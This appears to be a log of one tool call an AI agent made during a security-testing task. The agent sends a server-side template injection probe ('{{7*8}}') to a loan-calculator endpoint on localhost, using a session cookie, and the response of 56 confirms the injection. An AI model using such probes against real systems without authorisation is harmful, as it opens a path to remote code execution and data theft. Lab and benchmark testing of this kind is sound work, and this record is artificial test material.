# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-3-1
- **Call ID**: 3JXakgYOCK2MHjaWpdnCHB7EKLE

## Parameters

Parameter generation took **9.67s**

### Raw AI Response

``````````
```json
{
  "@action": "call-tool",
  "tool": "do_http_request",
  "params": {
    "url": "http://127.0.0.1:32785/total_loan_payments",
    "method": "GET",
    "query-params": "principal={{7*8}}&payment=212.47&term=60",
    "headers": "Cookie: session=eyJ1c2VyX2lkIjoxfQ.aq5SOw.d6Ig6TnaQG8eioiS2MTz4ZV6VBc",
    "https": "auto",
    "redirect-times": 0,
    "show-request": "yes",
    "timeout": 10
  },
  "call_expectations": "~3s, expect 56 in loan_principal field confirming SSTI control; if not 56 then engine mismatch"
}
```
``````````

### Parsed Parameters (YAML)

``````````yaml
headers: 'Cookie: session=eyJ1c2VyX2lkIjoxfQ.aq5SOw.d6Ig6TnaQG8eioiS2MTz4ZV6VBc'
https: auto
method: GET
query-params: principal={{7*8}}&payment=212.47&term=60
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:32785/total_loan_payments
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (GET http://127.0.0.1:32785/total_loan_payments)
[info] request packet (311 bytes):
GET /total_loan_payments?principal=%7B%7B7%2A8%7D%7D&payment=212.47&term=60 HTTP/1.1
Host: 127.0.0.1:32785
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Cookie: session=eyJ1c2VyX2lkIjoxfQ.aq5SOw.d6Ig6TnaQG8eioiS2MTz4ZV6VBc


[info] remote 127.0.0.1:32785 is open
[info] dns: 146ns, connect: 363.773µs, server: 7.603823ms, total: 9.029922ms
[info] response: HTTP/1.1 200 OK (body size: 133)
[info] request packet [size:311] saved to /home/djx/yakit-projects/temp/http-request-3927313393.txt
[info] response packet [size:376] saved to /home/djx/yakit-projects/temp/http-response-1025433914.txt
[info] response packet (376 bytes):
HTTP/1.1 200 OK
Date: Fri, 04 Dec 2026 09:27:06 GMT
Server: Apache/2.4.67 (Debian)
Cache-Control: public, max-age=0
Pragma: no-cache
Expires: 0
Vary: Cookie,Accept-Encoding
Content-Type: text/html; charset=utf-8
Content-Length: 133


        { "loan_principal": "56" ,"monthly_payment": "212.47", "loan_term_amount": "60", "total_loan_payments": "12748.2" }
        
``````````

## STDERR

(empty)
